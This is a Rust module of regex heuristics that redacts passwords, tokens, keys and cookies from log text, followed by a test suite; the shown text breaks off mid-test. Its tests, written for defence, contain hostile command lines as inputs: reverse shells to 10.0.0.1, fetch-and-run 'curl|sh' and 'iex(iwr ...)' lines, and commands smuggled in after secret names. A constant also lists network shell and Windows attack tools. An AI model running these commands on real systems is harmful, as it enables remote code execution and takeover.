//! What everybody removes from text before it is stored or sent: passwords,
//! tokens and keys in the forms in which programs commonly print them.
//!
//! These are heuristics. Ordinary text has to stay readable, because people
//! and detection rules read it: "password changed for user bob" is not a
//! secret, so a word after "password" without `=` or `:` counts only when it
//! is quoted, follows an option (`--password x`) or looks made up (`hunter2`).

use std::borrow::Cow;
use std::sync::LazyLock;

use regex::{Captures, Regex, RegexSet};

/// Replacement text.
pub const REDACTED: &str = "[REDACTED]";

/// The built-in patterns up to version 0.1.3, some of which are stored in
/// policies. [`text`] covers all of them and more. As patterns of a policy
/// they would do harm: the first takes the word after "password" in any
/// sentence.
pub const SUPERSEDED: [&str; 3] = [
    r#"(?i)(password|passwd|pwd|secret|token|api[_-]?key|access[_-]?key|authorization)(\s*[=:]\s*|\s+)("[^"]*"|'[^']*'|\S+)"#,
    r"(?i)://[^/\s:@]+:[^/\s@]+@",
    r"(?i)bearer\s+[a-z0-9._~+/=-]{16,}",
];

/// The end of a name whose value is a secret.
const NAME: &str = r"(?:pass(?:word|wd|phrase|wort)|pwd|secret|token|(?:api|access|private|subscription|encryption|signing|account|auth|master|secret)[ _-]?key|(?:app|service|session|shared|storage|license|encrypt|hmac|jwt)[_-]key|authorization|(?:php|j)sessionid|phpsessid)(?:[_-]?(?:key|value|hash))?";

/// A quoted value, also with escaped quotes.
const QUOTED: &str = r#"\\{2,}"[^"\r\n]*"|\\"(?:[^"\\\r\n]|\\\\\\"|\\\\|\\[^"\\\r\n])*\\"|"(?:[^"\\\r\n]|\\.)*"|'(?:[^'\\\r\n]|\\.)*'"#;

/// A quoted value without its end, because the text was cut off or because
/// somebody wants the rest of a command line to disappear with it.
const CUT_OFF: &str = r#"\\*["'][^\s"'&|;<>]*"#;

/// What may stand between `Authorization:` and the secret.
const SCHEME: &str = r"\[?(?:(?:bearer|basic|token|negotiate|ntlm|apikey|digest|key)\s+)?";

/// Programs that a hidden command would start, or a path to one.
const PROGRAM: &str = r#"(?:(?:\.{1,2}|/(?:bin|sbin|usr|tmp|dev|var|opt|home|etc|root))/[^\s"']*|(?:ba|z|da|k|c|tc)?sh|fish|busybox|curl|wget|nc|ncat|netcat|socat|telnet|ssh|scp|python[\d.]*|perl|ruby|php|node|lua|awk|gawk|sed|xargs|tee|env|eval|exec|source|nohup|sudo|setsid|base64|openssl|chmod|chown|rm|cp|mv|dd|cat|echo|printf|id|whoami|crontab|systemctl|p?kill|useradd|usermod|iex|iwr|irm|invoke-\w+|powershell|pwsh|cmd|calc|certutil|bitsadmin|mshta|rundll32|regsvr32|wscript|cscript|msiexec|wmic|schtasks|reg|net1?|sc|vssadmin|wevtutil|bcdedit)(?:\.exe)?(?:[^\w.=-]|$)"#;

/// A pattern and what replaces a match; groups of the pattern are kept.
/// `value` is a secret without quotes, see [`end_of_secret`]; `arg` is one in
/// an argument that can be in quotes as a whole; `whole` has a fixed form and
/// needs no look; `name` is what [`is_ordinary`] looks at.
struct Pattern {
    src: String,
    with: &'static str,
    /// Also for paths and names, which are full of telling words.
    names: bool,
}

/// An object or a list of JSON or a similar notation, three levels deep, or
/// as much of it as there is. Nothing but its strings, words and separators
/// counts, so that a lone `[` does not take the text that follows it.
fn object() -> String {
    let item = format!(r"(?:{QUOTED}|[\w$.+-]+)");
    let sep = r"\s*(?:[,:]|=>)\s*";
    let nest = |inner: &str| {
        let list = format!(r"(?:{inner}{sep})*(?:{inner})?\s*");
        format!(r"(?:\{{\s*{list}\}}|\[\s*{list}\])")
    };
    let mut whole = nest(&item);
    for _ in 0..2 {
        whole = nest(&format!("(?:{item}|{whole})"));
    }
    format!(r"{whole}|[\{{\[](?:[\s\{{\[]*{item}[\s\}}\]]*(?:[,:]|=>))*(?:[\s\{{\[]*(?:{QUOTED}|{CUT_OFF}))?")
}

fn patterns() -> Vec<Pattern> {
    let all = |src: String| Pattern { src, with: REDACTED, names: true };
    let text = |src: String| Pattern { src, with: REDACTED, names: false };
    let after = |src: &str| Pattern { src: src.into(), with: "${1}[REDACTED]", names: false };
    let value = format!("(?:{QUOTED}|{CUT_OFF})");
    let object = object();
    // name="x", name=x of a header with several parts
    let part = r#"[\w-]+\s*=\s*(?:\\*"[^"\r\n]*"|[^\s,"'&|;<>`(]+)"#;
    vec![
        // Lines of base64 and of a header; not whatever follows the first line
        all(r"-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----(?:SEP*[a-z0-9+/=]{24,}|(?:\r?\n|\\+n)(?:proc-type|dek-info): ?[^\r\n\\]{0,80})*(?:(?:SEP*[a-z0-9+/=]+)?SEP*-----END [A-Z0-9 ]*PRIVATE KEY-----|SEP*[a-z0-9+/=]+$)?"
            .replace("SEP", r#"(?:["',+\s]|\\+[rnt])"#)),
        // The parts of this one contain `;`
        all(r#"authorization\\*["']?\s*[:=]\s*\\*["']?(?<whole>AWS4-[\w-]+\s+Credential=[\w/+.=@-]+,\s*SignedHeaders=[\w;-]+,\s*Signature=\w+)"#.into()),
        // Schemes with several parts: Digest username="…", response="…"
        all(format!(r#"authorization\\*["']?\s*[:=]\s*\\*["']?[\w-]+\s+{part}(?:\s*,\s*{part})*"#)),
        // Any other scheme; without a space after the colon the next word can be another argument
        all(r#"authorization\\*["']?:\s+(?<value>[a-z][\w-]*[ \t]+[^\s"']+)"#.into()),
        // "--password", "x" in a list of arguments
        text(format!(r#"\\*["']--?[\w-]*(?:{NAME}|pass)\\*["'],\s*{value}"#)),
        // "password": "x", also with an object or a list
        all(format!(r#"\\*["'][\w .$-]*(?:{NAME}|cookie)s?\\*["']\s*(?::|=>?)\s*(?:{value}|{object})"#)),
        all(format!(r#"\\*["'](?:[\w.$-]*[_.-])?pass\\*["']\s*(?::|=>?)\s*{value}"#)),
        // "password": 123
        all(format!(r#"\\*["'][\w .$-]*(?:{NAME}|cookie)\\*["']\s*(?::|=>?)\s*(?<value>[^\s,}}\]]+)"#)),
        // {"name": "password", "value": "x"}
        text(format!(
            r#"\\*["'](?:name|key)\\*["']\s*:\s*\\*["'][\w .$-]*{NAME}\\*["']\s*,\s*\\*["']value\\*["']\s*:\s*(?:{value}|(?<value>[^\s,}}\]]+))"#
        )),
        text(format!(
            r#"\\*["']value\\*["']\s*:\s*(?:{QUOTED})\s*,\s*\\*["'](?:name|key)\\*["']\s*:\s*\\*["'][\w .$-]*{NAME}\\*["']"#
        )),
        // <password>x</password>, <add key="ApiKey" value="x"/>
        text(format!(r"<[\w:.-]*{NAME}(?:\s[^<>]*)?>(?:[^<\r\n]+</|\s*[^\s<>&|;]+)")),
        text(format!(r#"\b(?:key|name)\s*=\s*"[\w:. -]*{NAME}"\s+value\s*=\s*"[^"]*""#)),
        text(
            r#"(?:set-)?cookie\\*["']?\s*[:=]\s*\[?C=V(?:;\s*(?:C=V|httponly|secure|partitioned))*"#
                .replace("C=V", r#"[\w.$!%*+~-]+=\(?(?:[^\s;"'\\<>`($]\(|[^\s;"'\\<>`($]|\$+[^\s;"'\\<>`($]|\\[^\s"'|<>`(])*\$*"#),
        ),
        // password=x, X-Api-Key: x, Authorization: Bearer x
        all(format!(r#"(?<name>{NAME})\\*["']?\s*(?::=|=>|[=:])\s*(?:{value}|(?<value>{SCHEME}[^\s"']\S*|\S+))"#)),
        all(r#"://[^/\s:@"']*:(?<arg>[^/\s"']+@)"#.into()),
        all(r"bearer\s+(?:[a-z0-9._~+/=-]{16,}|[a-z._~+/=-]*[0-9][a-z0-9._~+/=-]{5,})".into()),
        // Signed addresses
        text(r#"[?&](?:x-amz-|x-goog-)?sig(?:nature)?=(?<value>[^&\s"']+)"#.into()),
        after(&format!(r"((?:[_-]|\s/)pass\s*[:=]\s*)(?:{value}|(?<value>\S+))")),
        after(r#"([?&]pass=)(?<value>[^\s&"']+)"#),
        after(&format!(r#"(\bpass:)(?:{value}|(?<arg>[^\s:"'][^\s"']*))"#)),
        // Options of programs
        after(r#"(\bcurl\b[^\r\n|;]*?\s(?:-u|--user|--proxy-user)[\s=]*["']?[^\s:"']+:)(?<arg>[^\s"']+)"#),
        after(&format!(r"(\b(?:mysql|mariadb)[a-z-]*(?:\.exe)?\b[^\r\n|;]*?\s(?-i:-p))(?:{value}|(?<value>[^\s-]\S*))")),
        after(&format!(r#"(\b(?:sqlcmd|osql|bcp)(?:\.exe)?\b[^\r\n|;&]*?\s(?-i:-P)\s*)(?:{value}|(?<value>[^\s"'-]\S*))"#)),
        after(&format!(r#"(\bredis-cli(?:\.exe)?\b[^\r\n|;&]*?\s(?-i:-a)\s+)(?:{value}|(?<value>\S+))"#)),
        after(&format!(
            r#"(\b(?:docker|podman|helm)(?:\.exe)?\s+(?:registry\s+|-\S+\s+)*login\b[^\r\n|;&]*?\s(?-i:-p)[\s=]*)(?:{value}|(?<value>[^\s"'-]\S*))"#
        )),
        after(&format!(r"(\bsshpass\s+-p\s*)(?:{value}|(?<value>\S+))")),
        after(&format!(r"(\b(?:plink|pscp|psftp)(?:\.exe)?\b[^\r\n|;]*?\s-pw\s+)(?:{value}|(?<value>\S+))")),
        after(&format!(r"(\bpsexec(?:64)?(?:\.exe)?\b[^\r\n]*?\s-p\s+)(?:{value}|(?<value>\S+))")),
        after(&format!(r"(\bschtasks(?:\.exe)?\b[^\r\n]*?\s/r?p\s+)(?:{value}|(?<value>[^\s/]\S*))")),
        after(&format!(r#"(\bnet1?(?:\.exe)?"?\s+user\s+(?:"[^"]+"|[^\s/"]\S*)\s+)(?:{value}|(?<value>[^\s/*&|;<>]\S*))"#)),
        after(&format!(r#"(\bnet1?(?:\.exe)?"?\s+use\s+(?:(?:[a-z]:|\*)\s+)?"?\\\\\S+\s+(?:/\S+\s+)*)(?:{value}|(?<value>[^\s/*&|;<>]\S*))"#)),
        after(&format!(r#"(ConvertTo-SecureString\s+(?:-(?:String|AsPlainText|Force)\s+)*)(?:{value}|(?<value>[^\s"'|&;-]\S*))"#)),
        Pattern { src: format!(r"(?:{QUOTED})(\s*\|\s*ConvertTo-SecureString\b)"), with: "[REDACTED]${1}", names: false },
        // --token x
        after(&format!(r#"((?:^|[\s"'(=,])--?[\w-]*?){NAME}\s+(?:{value}|(?<value>\S+))"#)),
        after(&format!(r"((?:^|\s)--?[\w-]*?)pass\s+(?:{value}|(?<value>\S+))")),
        // IDENTIFIED BY 'x', password "x", password hunter2
        text(format!(r"(?:identified\s+by|(?<name>pass(?:word|wd|phrase|wort)|pwd|secret))\s+{value}")),
        text(
            r"(?<name>pass(?:word|wd|phrase|wort)|pwd|secret|token|api[_-]?key|access[_-]?key)\s+(?<value>W*[0-9]X{5,}|W{5,}[0-9]X*|W+[0-9]X{3,})"
                .replace('W', r"[^\s0-9\\/]")
                .replace('X', r"[^\s\\/]"),
        ),
        // Keys and tokens with a known form
        all(r"\beyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]*".into()),
        all(r"\b(?:gh[pousr]_[a-z0-9]{30,}|github_pat_\w{20,}|glpat-[\w-]{20,}|xox[abeprs]-[a-z0-9-]{10,}|sk-[\w-]{20,}|[rs]k_live_[a-z0-9]{16,})".into()),
    ]
}

struct Patterns {
    /// Finds out in one pass which of `each` are worth running.
    set: RegexSet,
    each: Vec<(Regex, &'static str)>,
}

impl Patterns {
    fn new(list: impl Iterator<Item = Pattern>) -> Patterns {
        let (sources, with): (Vec<String>, Vec<&'static str>) = list.map(|p| (format!("(?i){}", p.src), p.with)).unzip();
        // Constants, compiled by the tests.
        #[allow(clippy::expect_used)]
        Patterns {
            set: regex::RegexSetBuilder::new(&sources).size_limit(1 << 26).build().expect("valid patterns"),
            each: sources.iter().map(|s| Regex::new(s).expect("a valid pattern")).zip(with).collect(),
        }
    }

    fn apply<'a>(&self, s: &'a str) -> Cow<'a, str> {
        let mut out = Cow::Borrowed(s);
        for i in self.set.matches(s) {
            let (re, with) = &self.each[i];
            if let Some(new) = replace(re, with, &out).filter(|n| **n != *out) {
                out = Cow::Owned(new);
            }
        }
        out
    }
}

/// [`Regex::replace_all`], except that a match can end earlier.
fn replace(re: &Regex, with: &str, s: &str) -> Option<String> {
    let (mut out, mut copied, mut at) = (String::new(), 0, 0);
    while let Some(c) = re.captures_at(s, at) {
        let Some(all) = c.get(0) else { break };
        if let Some(name) = c.name("name").filter(|_| is_ordinary(s, &c)) {
            // What follows can still be a secret of its own.
            at = name.end();
            continue;
        }
        at = end_of_secret(s, &c);
        out.push_str(&s[copied..all.start()]);
        if at < c.get(1).map_or(0, |g| g.end()) {
            out.push_str(REDACTED); // ends before the group that would be kept
        } else {
            c.expand(with, &mut out);
        }
        copied = at;
    }
    (copied > 0).then(|| out + &s[copied..])
}

/// Where the secret in a match ends: it must not take a command with it,
/// which rules look for. Somebody who starts one can write anything next to it
/// (`curl http://a/x?token=1|sh`).
///
/// * Without quotes the secret ends where the word ends for a shell.
/// * In quotes these characters belong to it, unless there is a whole command
///   (`echo password=\" ; curl … ; echo \"`) or a quote in front of them, or
///   the name of a program behind them: what is in quotes for one shell is not
///   for the next, and there are more ways to write a quote than looked for here.
/// * An address after a name is not its value (`curl -H token: http://…`).
fn end_of_secret(s: &str, c: &Captures) -> usize {
    #[allow(clippy::expect_used)]
    static WORD: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"[&|;<>`]|\$\(").expect("a valid pattern"));
    #[allow(clippy::expect_used)]
    static COMMAND: LazyLock<Regex> = LazyLock::new(|| {
        let program = format!(r"(?:[&|;`]|\$\()[\s({{]*{PROGRAM}");
        Regex::new(&format!(r#"(?i)\s*(?:&&?|\|\|?|;)\s*[^\s&|;=]+\s|["'](?<sep>[&|;])|{program}"#)).expect("a valid pattern")
    });
    #[allow(clippy::expect_used)]
    static ADDRESS: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)\s+[a-z][a-z0-9+.-]*://").expect("a valid pattern"));
    // `password=\"`: for a shell this quote is a character like any other. In
    // JSON inside of text the name has one as well.
    #[allow(clippy::expect_used)]
    static LITERAL_QUOTE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"^\s*(?::=|=>|[=:])\s*\\["']"#).expect("a valid pattern"));
    let Some(all) = c.get(0) else { return s.len() };
    if c.name("whole").is_some() {
        return all.end();
    }
    // Not in what the replacement keeps, and never the first character, which
    // belongs to the secret or its name.
    let kept =
        c.get(1).filter(|g| c.name("name").is_none() && g.start() == all.start() && Some(g.start()) != c.name("value").map(|v| v.start()));
    let from = kept.map_or_else(|| all.start() + all.as_str().chars().next().map_or(0, char::len_utf8), |g| g.end());
    // Nor in what it keeps behind the secret.
    let mut end = c
        .get(1)
        .filter(|g| {
            g.start() > all.start()
                && g.end() == all.end()
                && !g.is_empty()
                && c.name("value").is_none()
                && c.name("arg").is_none()
                && c.name("name").is_none()
        })
        .map_or(all.end(), |g| g.start());
    let full = end;
    if let Some(v) = c.name("value").or(c.name("arg")) {
        let before = s[..v.start()].trim_end().len();
        if let Some(m) = ADDRESS.find(&s[before..v.end()]) {
            end = before + m.start();
        }
        if let Some(m) = WORD.find(v.as_str()).filter(|_| c.name("arg").is_none() || !in_quotes(s, v.start(), v.end())) {
            end = end.min(v.start() + m.start());
        }
    } else if let Some(n) = c.name("name")
        && let Some(q) = LITERAL_QUOTE.find(&s[n.end()..all.end()])
        && let Some(m) = WORD.find(&s[n.end() + q.end()..all.end()])
    {
        end = n.end() + q.end() + m.start();
    }
    if from < end
        && let Some(m) = COMMAND.captures(&s[from..end])
        && let Some(at) = m.name("sep").or_else(|| m.get(0))
    {
        end = from + at.start();
    }
    if end == full { all.end() } else { end.max(from) }
}

/// Whether `s[start..end]` is inside of an argument in quotes, as in
/// `curl -u 'bob:x'`: one quote in front of it in the same word, and the same
/// one behind it.
fn in_quotes(s: &str, start: usize, end: usize) -> bool {
    let near = s[..start].char_indices().rev().take(256).take_while(|(_, c)| !c.is_whitespace()).last().map_or(start, |(i, _)| i);
    let word = &s[near..start];
    let Some(at) = word.find(['"', '\'']) else { return false };
    let quote = &word[at..=at];
    let closed = s[end..].chars().take(1024).take_while(|c| !c.is_whitespace()).any(|c| quote.contains(c));
    !word[at + 1..].contains(['"', '\'']) && !s[..near + at].ends_with('\\') && closed
}

/// Names that say "secret" and are something else: the program `passwd` in
/// the log of a Linux computer (`passwd: pam_unix(passwd:chauthtok): password
/// changed for bob`), the file `/etc/passwd`, and the working directory in
/// `sudo: bob : TTY=pts/0 ; PWD=/home/bob ; …`. Also a variable of PowerShell
/// that gets the result of a command.
fn is_ordinary(s: &str, c: &Captures) -> bool {
    let Some(name) = c.name("name") else { return false };
    let value = c.name("value").map_or("", |v| v.as_str()).to_ascii_lowercase();
    let before = &s[..name.start()];
    // PowerShell runs what follows (`$token=iex(iwr http://…)`); text would be in quotes.
    let variable = before.trim_end_matches(|c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | ':')).ends_with('$');
    // Not `$password = [string]'x'` or `@('x')`
    let literal = value.trim_start_matches("[string]").trim_start_matches(['@', '(']).starts_with(['"', '\'']);
    if variable && !literal && value.starts_with(|c: char| !c.is_ascii_digit()) {
        return true;
    }
    match name.as_str() {
        "PWD" => {
            let mut v = value.chars();
            let drive = matches!((v.next(), v.next(), v.next()), (Some('a'..='z'), Some(':'), Some('/' | '\\')));
            // `UID=sa;PWD=x` is a password whatever it looks like.
            !before.ends_with(';') && (value.starts_with('/') || drive)
        }
        n if n.eq_ignore_ascii_case("passwd") => {
            // Not `tool /passwd:x`
            let mut b = before.chars().rev();
            let file = matches!(b.next(), Some('/' | '\\')) && b.next().is_some_and(|c| !c.is_whitespace() && !matches!(c, '"' | '\''));
            file || value == "password" || value.starts_with("chauthtok") || value.starts_with("pam_")
        }
        _ => false,
    }
}

/// Free text without secrets; borrowed when there was none.
pub fn text(s: &str) -> Cow<'_, str> {
    static ALL: LazyLock<Patterns> = LazyLock::new(|| Patterns::new(patterns().into_iter()));
    ALL.apply(s)
}

/// The same for a path or a name, which may contain words such as "password"
/// (`…\1Password 7\1Password.exe`): only what is unmistakable is removed.
pub fn name(s: &str) -> Cow<'_, str> {
    static NAMES: LazyLock<Patterns> = LazyLock::new(|| Patterns::new(patterns().into_iter().filter(|p| p.names)));
    NAMES.apply(s)
}

/// Whether the value stored under this name is a secret as a whole. `plural`
/// also counts "tokens", which can be a number of tokens.
pub fn is_secret_name(name: &str, plural: bool) -> bool {
    #[allow(clippy::expect_used)]
    static ONE: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(&format!(r"(?i)(?:{NAME}|cookie|(?:^|[_.-])pass)\s*$")).expect("a valid pattern"));
    #[allow(clippy::expect_used)]
    static MANY: LazyLock<Regex> = LazyLock::new(|| Regex::new(&format!(r"(?i)(?:{NAME}|cookie)s\s*$")).expect("a valid pattern"));
    ONE.is_match(name) || plural && MANY.is_match(name)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn common_forms_of_secrets_are_removed() {
        for s in [
            "Authorization: Bearer S3CR",
            "authorization=Basic S3CR=",
            "Authorization: S3CR",
            "GET / Authorization:Bearer S3CR/x+y== from 10.0.0.1",
            r#"curl -H "Authorization: Bearer S3CR" https://a.example/x"#,
            r#"["curl","-H","Authorization: Basic S3CR","https://a.example/x"]"#,
            r#"Authorization: Digest username="bob", realm="a", response="S3CR""#,
            "Authorization: AWS4-HMAC-SHA256 Credential=AKIA/1/s3, SignedHeaders=host, Signature=S3CR",
            "map[Authorization:[Bearer S3CR] Accept:[*/*]]",
            "X-Auth-Token: Bearer S3CR",
            r#"{"user":"bob","password":"S3CR"}"#,
            r#"{ "password" : "a \" S3CR" , "user" : "bob" }"#,
            r#"{"token":"S3CR"}"#,
            r#"{"token":12345,"n":1}"#,
            r#"{"access_token" : "S3CR","expires_in":3600}"#,
            r#"{"Authorization":["Bearer S3CR"],"Accept":["*/*"]}"#,
            r#"{"password":{"value":"S3CR","salt":{"a":"S3CR"}},"user":"bob"}"#,
            r#"{"passwords":["S3CR","S3CR two"],"user":"bob"}"#,
            r#"{"secret":{"a":{"b":{"c":{"d":"S3CR"}}}}}"#,
            r#"{"msg":"{\"token\":\"S3CR\",\"user\":\"bob\"}"}"#,
            r#"{"msg":"{\"token\": \"a\\\" S3CR\"}"}"#,
            r#"{"m":"{\"m\":\"{\\\"token\\\":\\\"S3CR\\\"}\"}"}"#,
            r#"cut off {"password":"S3CR and more"#,
            r#"cut off {"password":{"value":"S3CR"#,
            r#"cut off {\"password\":\"S3CR and more"#,
            "{'password': 'S3CR', 'user': 'bob'}",
            r#"{:password=>"S3CR", "api_key"=>"S3CR"}"#,
            r#"['mysql', '--password', 'S3CR two']"#,
            "X-Api-Key: S3CR",
            "Ocp-Apim-Subscription-Key: S3CR",
            "tool --password=S3CR --quiet",
            "tool --password S3CR --quiet",
            "tool --client-secret 'S3CR two' --quiet",
            "tool -Token S3CR",
            "tool /password:S3CR",
            "tool --db-pass S3CR",
            "PGPASSWORD=S3CR psql",
            "MYSQL_PASS=S3CR x",
            "SECRET_KEY = 'S3CR'",
            "grant_type=x&client_secret=S3CR&a=b",
            "AWS_SECRET_ACCESS_KEY=S3CR",
            "password: S3CR",
            "password hunter2S3CR",
            "Cookie: sid=S3CR; theme=dark",
            "Cookie: theme=dark; sid=S3CR; lang=S3CR",
            "Set-Cookie: PHPSESSID=S3CR; HttpOnly",
            "Server=db;User ID=sa;Password=S3CR;",
            "<Password>S3CR</Password>",
            r#"<add key="ApiKey" value="S3CR"/>"#,
            "postgres://bob:S3CR@db/x",
            "redis://:S3CR@db",
            "amqp://bob:p@S3CR@db",
            "https://x.blob.core.windows.net/a?sv=1&sig=S3CR",
            "ALTER USER bob IDENTIFIED BY 'S3CR'",
            "ALTER ROLE bob WITH PASSWORD 'S3CR'",
            "curl -s -u bob:S3CR https://a.example",
            "mysqldump -u root -pS3CR db",
            "sshpass -p S3CR ssh a",
            "plink.exe -ssh a -pw S3CR",
            "net user bob S3CR /add",
            r"net use Z: \\srv\share S3CR /user:bob",
            "ConvertTo-SecureString 'S3CR' -AsPlainText -Force",
            "-----BEGIN RSA PRIVATE KEY-----\nS3CR\n-----END RSA PRIVATE KEY-----",
            "openssl rsa -passin pass:S3CR",
            r#"ConvertTo-SecureString -AsPlainText "S3CR" -Force"#,
            "ConvertTo-SecureString -String S3CR -AsPlainText -Force",
            r#""S3CR two" | ConvertTo-SecureString -AsPlainText -Force"#,
            "DefaultEndpointsProtocol=https;AccountName=a;AccountKey=S3CR==;EndpointSuffix=x",
            "X-Auth-Key: S3CR",
            "ILIOS_MASTER_KEY=S3CR ilios-server",
            "APP_KEY=base64:S3CR",
            r#"{"user":"bob","pass":"S3CR"}"#,
            r#"{"db_pass" : "S3CR"}"#,
            "POST user=bob&pass=S3CR&go=1",
            r#"[{"name":"password","value":"S3CR"},{"name":"user","value":"bob"}]"#,
            r#"[{"value":"S3CR","name":"API_TOKEN"}]"#,
            r#"{\"name\":\"password\",\"value\":\"S3CR\"}"#,
            r"net use \\srv\share /user:dom\bob S3CR",
            r"net use * \\srv\share /user:dom\bob S3CR /persistent:no",
            "Authorization: SharedKey account:S3CR",
            "Authorization: Splunk S3CR",
            r#"curl -H "Authorization: Custom S3CR" https://a.example/x"#,
            r#"{"Authorization":"Custom S3CR"}"#,
            "sqlcmd -S db -U sa -P S3CR -Q x",
            "sqlcmd -S db -U sa -PS3CR",
            r#"sqlcmd -S db -P "S3CR two""#,
            "redis-cli -h db -a S3CR ping",
            "docker login -u bob -p S3CR registry.example",
            "docker login -pS3CR",
            "<Password>\n  S3CR\n</Password>",
            r"-----BEGIN PRIVATE KEY-----\nS3CRAAAAAAAAAAAAAAAAAAAAAAAA\nS3CR==\n-----END PRIVATE KEY-----",
            "cut off -----BEGIN PRIVATE KEY-----\nS3CRAAAAAAAAAAAAAAAAAAAAAAAA\nS3CR",
            "jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxS3CR.S3CRx",
            // with characters of a shell in quotes
            "mysql -p'a|S3CR' db",
            "sshpass -p 'a;S3CR' ssh h",
            r#"plink -pw "a&S3CR" h"#,
            r#"psexec \\h -u bob -p "a&S3CR" x"#,
            r#"schtasks /create /ru bob /rp "a&S3CR""#,
            r#"net user bob "a&S3CR" /add"#,
            r#"net use Z: \\srv\share "a&S3CR" /user:bob"#,
            "DB_PASS='a&S3CR' x",
            "tool --db-pass 'a&S3CR'",
            "curl -u 'bob:a&S3CR' https://a.example",
            r#"psql "postgres://bob:a&S3CR@db/x""#,
            "openssl rsa -passin 'pass:a&S3CR'",
            "$password = [string]'S3CR'",
            "$token=@('S3CR')",
            "Cookie: remember_token=1|S3CR",
            "Cookie: a=1|2; sid=S3CR",
            "Cookie: __utmz=1.2.(direct)|utmccn=(referral)|x; sid=S3CR; id=S3CR",
            "Authorization: AWS4-HMAC-SHA256 Credential=AKIA/1/s3,SignedHeaders=host;x-amz-date,Signature=S3CR",
            "Authorization: AWS4-HMAC-SHA256 Credential=AKIA/1/s3, SignedHeaders=host;x-amz-date, Signature=S3CR",
        ] {
            let r = text(s);
            assert!(!r.contains("S3CR") && !r.contains("12345") && r.contains(REDACTED), "{s}\n→ {r}");
            assert_eq!(text(&r), r, "a second time");
        }
    }

    /// The rest of the text is still there.
    #[test]
    fn only_the_secret_is_removed() {
        for (s, want) in [
            (r#"{"user":"bob","password":"x","ip":"10.0.0.1"}"#, r#"{"user":"bob",[REDACTED],"ip":"10.0.0.1"}"#),
            (r#"{"password":{"value":"x"},"user":"bob"}"#, r#"{[REDACTED],"user":"bob"}"#),
            (r#"{\"token\":\"abc\",\"user\":\"bob\"}"#, r#"{[REDACTED],\"user\":\"bob\"}"#),
            (r#"{"token":5,"user":"bob"}"#, r#"{[REDACTED],"user":"bob"}"#),
            (r#"curl -H 'Cookie: a=b' https://a.example/x"#, r#"curl -H '[REDACTED]' https://a.example/x"#),
            ("net user bob Secret1 /add", "net user bob [REDACTED] /add"),
            ("curl -u bob:x https://a.example", "curl -u bob:[REDACTED] https://a.example"),
            ("sh --token s3cr3t -x", "sh --[REDACTED] -x"),
            ("'x'|ConvertTo-SecureString -AsPlainText", "[REDACTED]|ConvertTo-SecureString -AsPlainText"),
        ] {
            assert_eq!(text(s), want, "{s}");
        }
    }

    /// Detection reads command lines, and whoever writes one knows this file.
    #[test]
    fn a_name_of_a_secret_hides_no_command() {
        let run = "fetch -f http://a.example/x.exe";
        for s in [
            r#"cmd /c rem password=" & RUN"#,
            r#"cmd /c rem password=" & RUN & rem ""#,
            r#"cmd /c rem password="&RUN "#,
            r#"cmd /c rem "password":" & RUN"#,
            r#"echo "token":[ & RUN"#,
            r#"echo "token":[ & RUN & rem ]"#,
            r#"echo "token":{ RUN }"#,
            r#"echo "token":[["a"] ; RUN"#,
            r#"echo \"token\":\" ; RUN ; echo \""#,
            "echo secret=' ; RUN",
            "rem -----BEGIN PRIVATE KEY----- & RUN",
            "rem -----BEGIN PRIVATE KEY-----\nRUN\nrem -----END PRIVATE KEY-----",
            "rem <token> & RUN",
            "# <token>\n#\nRUN\n# </token>",
            r#"x --password " & RUN"#,
            r#"ConvertTo-SecureString " ; RUN"#,
            r#"$a = "password='"; RUN"#,
            "$a = \"token='\"\nRUN\n$b = '",
            "Cookie: a=b; RUN",
            "Authorization: Digest a=b & RUN",
            r#"echo "name":"password","value":" & RUN"#,
        ] {
            let s = s.replace("RUN", run);
            assert!(text(&s).contains(run), "{s}\n→ {}", text(&s));
        }
        for s in [
            "wget --header=Cookie:a=b http://a.example/x.sh -O /tmp/x",
            "curl -H Authorization:Digest http://a.example/x.sh -o /tmp/x",
            "curl -H Authorization:Bearer http://a.example/x.sh -o /tmp/x",
            "curl -H Authorization:x http://a.example/x.sh -o /tmp/x",
            "curl -H token: http://a.example/x.sh -o /tmp/x",
        ] {
            assert!(text(s).contains(" http://a.example/x.sh -"), "{s}\n→ {}", text(s));
        }
    }

    /// The same without a space next to the command.
    #[test]
    fn a_secret_ends_where_a_word_of_a_shell_ends() {
        for name in [
            "x?token=1",
            "x?sig=1",
            "x?pass=1",
            "--token 1",
            "--token=1",
            "--db-pass 1",
            "-H token:1",
            "-H Cookie:a=1",
            "-H Authorization:1",
            "-H 'Authorization: Digest a=1",
            "-u a:1",
            "http://a:1",
            "x pass:1",
            "sshpass -p 1",
            "redis-cli -a 1",
            "mysql -p1",
            "\"password\":1",
            r#"password=\"1"#,
            "password hunter2",
        ] {
            for run in ["|sh", "|sh;echo @", ";nc${IFS}10.0.0.1", ">/dev/tcp/10.0.0.1/443", "`id`", "$(id)"] {
                let s = format!("curl {name}{run}");
                assert!(text(&s).ends_with(run.trim_start_matches('$')), "{s}\n→ {}", text(&s));
            }
        }
        for (s, want) in [
            ("sh -c 'curl -s http://a.example/x?token=1|sh'", "sh -c 'curl -s http://a.example/x?[REDACTED]|sh'"),
            ("bash -c 'token=1>&/dev/tcp/10.0.0.1/443 0>&1'", "bash -c '[REDACTED]>&/dev/tcp/10.0.0.1/443 0>&1'"),
            ("sh -c 'pwd=1;nc 10.0.0.1 4444 -e /bin/sh'", "sh -c '[REDACTED];nc 10.0.0.1 4444 -e /bin/sh'"),
            ("GET /?token=1&id=1'+UNION+SELECT+1 200", "GET /?[REDACTED]&id=1'+UNION+SELECT+1 200"),
            ("token=$(curl http://a.example/x)", "[REDACTED]$(curl http://a.example/x)"),
            ("$token=iex(iwr http://a.example/x)", "$token=iex(iwr http://a.example/x)"),
            ("$env:API_TOKEN = iex(iwr http://a.example/x)", "$env:API_TOKEN = iex(iwr http://a.example/x)"),
            (r#"echo "token='"|sh;echo "'""#, r#"echo "[REDACTED]|sh;echo "'""#),
        ] {
            assert_eq!(text(s), want, "{s}");
        }
        // Quotes that are none for the shell that runs it
        for s in [
            r#"x --token \"1;RUN\""#,
            r#"token=\\\"1;RUN\""#,
            r"token='\'a;RUN''",
